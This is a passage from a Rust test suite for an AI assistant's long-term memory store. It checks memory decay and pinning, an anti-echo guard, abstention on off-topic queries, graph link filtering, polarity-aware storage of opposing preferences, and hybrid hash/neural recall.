            new_stab > 14.0,
            "Expected spaced FSRS stability growth, got {new_stab}"
        );
        let after_cited = mgr.db().get_memory_by_id(&saved.id).unwrap().unwrap();
        assert_eq!(after_cited.cited_used_count, 1);

        // Pinned old low-importance episodic memory resists AutoDream archival while unpinned twin is archived
        let old_ts = (chrono::Utc::now() - chrono::Duration::days(60)).to_rfc3339();
        let pinned_old = aemeath_core::CanonicalMemoryItem {
            id: "ep-pinned".into(),
            category: "note".into(),
            content: "Pinned milestone note from 60 days ago".into(),
            memory_type: "episodic".into(),
            importance: 0.30,
            is_pinned: true,
            created_at_utc: old_ts.clone(),
            updated_at_utc: old_ts.clone(),
            valid_from_utc: old_ts.clone(),
            ..Default::default()
        };
        let unpinned_old = aemeath_core::CanonicalMemoryItem {
            id: "ep-unpinned".into(),
            category: "note".into(),
            content: "Ephemeral unpinned observation from 60 days ago".into(),
            memory_type: "episodic".into(),
            importance: 0.30,
            is_pinned: false,
            created_at_utc: old_ts.clone(),
            updated_at_utc: old_ts.clone(),
            valid_from_utc: old_ts,
            ..Default::default()
        };
        mgr.db().upsert_memory_item(&pinned_old).unwrap();
        mgr.db().upsert_memory_item(&unpinned_old).unwrap();

        let cons = MemoryConsolidationService::new(mgr.clone());
        let rep = cons.run_consolidation().unwrap();
        assert!(rep.decayed_archived >= 1);
        assert_eq!(
            mgr.db()
                .get_memory_by_id("ep-pinned")
                .unwrap()
                .unwrap()
                .status,
            "active"
        );
        assert_eq!(
            mgr.db()
                .get_memory_by_id("ep-unpinned")
                .unwrap()
                .unwrap()
                .status,
            "archived"
        );

        // Anti-echo guard blocks assistant-authored replies from self-promoting into user beliefs
        let echo = mgr
            .add_or_evolve_memory_v8(
                "我喜欢喝燕麦拿铁",
                "preference",
                "belief",
                "",
                None,
                "assistant_reply",
                0.9,
                0.8,
                "assistant",
                false,
            )
            .unwrap();
        assert!(echo.is_none());
    }

    #[test]
    fn prec01_crag_abstention_gate_and_hub_damped_graph_links() {
        let mgr = make_manager();
        mgr.add_or_evolve_memory(
            "我平时喜欢喝无糖冰美式咖啡",
            "preference",
            "belief",
            "",
            None,
            "user",
            0.95,
            0.95,
        )
        .unwrap();
        mgr.add_or_evolve_memory(
            "本项目采用 Rust 和 SQLite WAL 模式",
            "work",
            "semantic",
            "",
            Some(MemorySensitivityTier::L0General),
            "user",
            0.95,
            0.95,
        )
        .unwrap();

        // Completely unrelated query MUST abstain with 0 memories!
        let abstained = mgr
            .recall_sync("quantum entanglement superconductor 9921", 5)
            .unwrap();
        assert!(
            abstained.items.is_empty(),
            "CRAG abstention gate must return 0 memories for off-topic query, got {:?}",
            abstained
                .items
                .iter()
                .map(|m| &m.content)
                .collect::<Vec<_>>()
        );

        // Related query still recalls cleanly
        let hit = mgr.recall_sync("Rust SQLite WAL", 5).unwrap();
        assert_eq!(hit.items.len(), 1);

        // Inverse-degree hub damping + excludes supersedes/contradicts links in 1-hop expansion
        let seed_id = hit.items[0].id.clone();
        let specific_neighbor = mgr
            .add_or_evolve_memory(
                "Specific architecture note about Tokio async runtime",
                "work",
                "semantic",
                "spec_tok",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.8,
                0.7,
            )
            .unwrap()
            .unwrap();
        let superseded_neighbor = mgr
            .add_or_evolve_memory(
                "Contradicted legacy architecture note about blocking IO",
                "work",
                "semantic",
                "old_io",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.8,
                0.7,
            )
            .unwrap()
            .unwrap();
        let now = chrono::Utc::now().to_rfc3339();
        mgr.db()
            .upsert_memory_link(&aemeath_core::MemoryLink {
                id: "lnk-specific".into(),
                source_memory_id: seed_id.clone(),
                target_memory_id: specific_neighbor.id.clone(),
                relation_type: "related_entity".into(),
                weight: 0.7,
                created_at_utc: now.clone(),
            })
            .unwrap();
        mgr.db()
            .upsert_memory_link(&aemeath_core::MemoryLink {
                id: "lnk-contradicts".into(),
                source_memory_id: seed_id.clone(),
                target_memory_id: superseded_neighbor.id.clone(),
                relation_type: "contradicts".into(),
                weight: 0.99,
                created_at_utc: now,
            })
            .unwrap();
        let semantic_links = mgr.db().list_semantic_links_with_degree(&seed_id).unwrap();
        assert!(semantic_links
            .iter()
            .any(|(id, _, _)| id == &specific_neighbor.id));
        assert!(
            semantic_links
                .iter()
                .all(|(id, _, _)| id != &superseded_neighbor.id),
            "contradicts/supersedes links MUST be excluded from semantic 1-hop graph expansion"
        );
    }

    #[test]
    fn prec02_clause_scoped_polarity_divergence_preserves_opposing_rules() {
        let v_like = LocalSemanticHashEmbedder::embed("我爱吃香菜");
        let v_like2 = LocalSemanticHashEmbedder::embed("我喜欢吃香菜，最爱吃火锅");
        let v_hate = LocalSemanticHashEmbedder::embed("我不吃香菜，讨厌香菜");

        let sim_pos_pos = LocalSemanticHashEmbedder::cosine_similarity(&v_like, &v_like2);
        let sim_pos_neg = LocalSemanticHashEmbedder::cosine_similarity(&v_like, &v_hate);
        assert!(
            sim_pos_neg < sim_pos_pos,
            "Opposing polarity similarity ({sim_pos_neg:.4}) must be lower than positive-positive ({sim_pos_pos:.4})"
        );

        // Both opposing memories are preserved cleanly in storage without false merge
        let mgr = make_manager();
        let m_pos = mgr
            .add_or_evolve_memory(
                "我爱吃香菜",
                "preference",
                "belief",
                "",
                None,
                "user",
                0.9,
                0.8,
            )
            .unwrap()
            .unwrap();
        let m_neg = mgr
            .add_or_evolve_memory(
                "我不吃香菜，讨厌香菜",
                "preference",
                "belief",
                "",
                None,
                "user",
                0.9,
                0.8,
            )
            .unwrap()
            .unwrap();
        assert_ne!(m_pos.id, m_neg.id);
        assert_eq!(m_pos.polarity, 1);
        assert_eq!(m_neg.polarity, -1);
        assert_eq!(mgr.db().list_memories(true).unwrap().len(), 2);
    }

    #[test]
    fn prec03_partial_neural_coverage_union_recalls_hash_only_memory() {
        let mgr = make_manager();
        let mut ids = Vec::new();
        for i in 1..=20 {
            let content = if i == 18 {
                "Memory 18 unique xylophone astronomy observatory schedule".to_string()
            } else {
                format!("Routine engineering checklist item number {i}")
            };
            let saved = mgr
                .add_or_evolve_memory(
                    &content,
                    "fact",
                    "semantic",
                    &format!("item_{i}"),
                    Some(MemorySensitivityTier::L0General),
                    "user",
                    0.9,
                    0.7,
                )
                .unwrap()
                .unwrap();
            ids.push(saved.id);
        }

        // Only 2 of 20 memories (10% < 90% coverage) have neural vectors!
        let neural_model = "qwen3-embedding:0.6b";
        let qvec = VectorMathSq8::truncate_mrl_and_normalize(&vec![0.1f32; 64], 64);
        let (blob, scale) = VectorMathSq8::quantize_sq8(&qvec);
        let partial_recs: Vec<aemeath_core::MemoryVectorRecord> = ids[..2]
            .iter()
            .map(|mid| aemeath_core::MemoryVectorRecord {
                memory_id: mid.clone(),
                model: neural_model.into(),
                dimensions: 64,
                vector_blob: blob.clone(),
                quantization: "sq8".into(),
                scale,
            })
            .collect();
        mgr.db().upsert_memory_vectors(&partial_recs).unwrap();

        let (hits, used_model) = mgr
            .vectors()
            .search_with_neural_query_vec("xylophone astronomy observatory", neural_model, &qvec, 5)
            .unwrap();
        assert!(used_model.contains("hash_union"));
        assert!(
            hits.iter().any(|(id, _)| id == &ids[17]),
            "Hash-only memory #18 MUST be retrieved via score-space union when neural coverage < 90%"
        );
    }
}
